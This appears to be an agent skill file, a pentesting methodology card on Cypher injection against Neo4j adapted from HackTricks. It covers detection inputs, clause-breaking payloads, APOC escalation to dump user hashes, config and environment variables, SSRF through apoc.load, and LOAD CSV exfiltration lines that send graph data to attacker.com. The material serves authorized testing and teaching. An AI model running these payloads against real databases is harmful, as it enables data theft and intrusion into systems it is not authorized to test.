---
name: cypher-injection
description: Cypher and graph-query injection against Neo4j and other graph databases. Covers breaking out of a Cypher clause to read or modify arbitrary nodes, error-based exfiltration, and pivoting to SSRF/RCE through APOC procedures (apoc.load.*, apoc.* side effects). Triggers: a Neo4j-backed app, Cypher in the stack, graph search/filter parameters. Use when user input reaches a Cypher statement.
---

# cypher-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `cypher-injection-neo4j.md`

## Cards

<!-- card:cypher-injection-neo4j.md -->
### ▸ Cypher Injection (Neo4j)
*source: `methodology/cards/vuln/cypher-injection-neo4j.md`*

# Cypher Injection (Neo4j)

`pentesting-web/sql-injection/cypher-injection-neo4j.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/cypher-injection-neo4j.md)

> Untrusted input concatenated into a Neo4j Cypher query lets an attacker alter query structure to read/modify graph data, exfiltrate via LOAD CSV, dump user hashes/config through APOC, and pivot to SSRF.

## Fire when you see (fingerprints)
- App backed by Neo4j building Cypher by string concatenation (e.g. MATCH (c:Character) WHERE c.name = '<input>' RETURN c)
- Neo4j error strings returned on ' " ) \' 12/0 input
- Numeric parameter where 41+2-1 behaves like 42
- APOC procedures installed/allowed (apoc.*)


## Detection
- Errors: send ' " ) \' 12/0 or ' or 1=1 and look for a Neo4j error
- Boolean: compare ' or 1=1 // with ' or 1=0 // (or " or True // vs " or False //)
- OOB: LOAD CSV FROM 'https://attacker.com' AS b RETURN b// (built-in, fires an OAST probe)
- Time: no native sleep, use APOC: Jane' RETURN 1 UNION CALL apoc.util.sleep(10000) RETURN 1 //


## Exploitation
- Cypher comments start with // to truncate the original query
- Keep the injected part running even when the MATCH returns no rows: start a new part with WITH, or close the statement and UNION (both sides return same columns, hence RETURN 1)
- Blind exfiltration: LOAD CSV sends one GET per row; concatenate data into the URL to leak it
- Error-based echo: wrap data in Date() so the conversion error echoes it (RETURN a ORDER BY a.title,Date(keys(a)))
- If an error reveals the return variable name, ' or 1=1 RETURN c// dumps all nodes without knowing labels


## Escalation
- apoc.systemdb.graph(): read system DB incl. user hashes stored as SHA-256,<hash>,<salt>,1024 (needs admin)
- apoc.config.list()/apoc.config.map(): dump server config and env vars (needs dbms.security.procedures.unrestricted incl. apoc.*)
- apoc.load.jsonParams / apoc.load.csvParams: arbitrary HTTP method/headers/body -> SSRF against internal APIs
- apoc.convert.toJson(n): serialize a whole node to one string for exfil
- Cloud integrations reachable depending on enabled procedures


## Bypasses
- Clause-aware closing payloads depending on where input lands (WHERE clause vs node property map vs relationship pattern)
- dbms.procedures()/dbms.functions() on older Neo4j; Neo4j 5 uses SHOW PROCEDURES / SHOW FUNCTIONS


## Payloads
```
' OR 1=1 WITH 0 as _l00 <query> RETURN 1 //
'}) RETURN 1 UNION MATCH (n) <query> RETURN 1 //
'}]-() RETURN 1 UNION MATCH (n) <query> RETURN 1 //
LOAD CSV FROM 'https://attacker.com' AS b RETURN b//
' OR 1=1 WITH 1 as a MATCH (f:Flag) UNWIND keys(f) as p LOAD CSV FROM 'https://attacker.com/?'+p+'='+toString(f[p]) AS l RETURN 0 as _0 //
' OR 1=1 WITH 1 as a CALL dbms.components() YIELD name,versions,edition UNWIND versions as version LOAD CSV FROM 'https://attacker.com/?version='+version AS l RETURN 0 as _0 //
Jane' RETURN 1 UNION CALL apoc.util.sleep(10000) RETURN 1 //
```


## Tools
- APOC (Neo4j procedure library)
- OAST/collaborator server (for LOAD CSV probes)


## Notes
- Defense: parameterize values, allowlist identifiers/fragments that cannot be parameterized
- Both UNION sides must return the same columns (hence RETURN 1)
- apoc.* procedures only usable when installed and allowed


## Related
- sql-injection
- ssrf

---

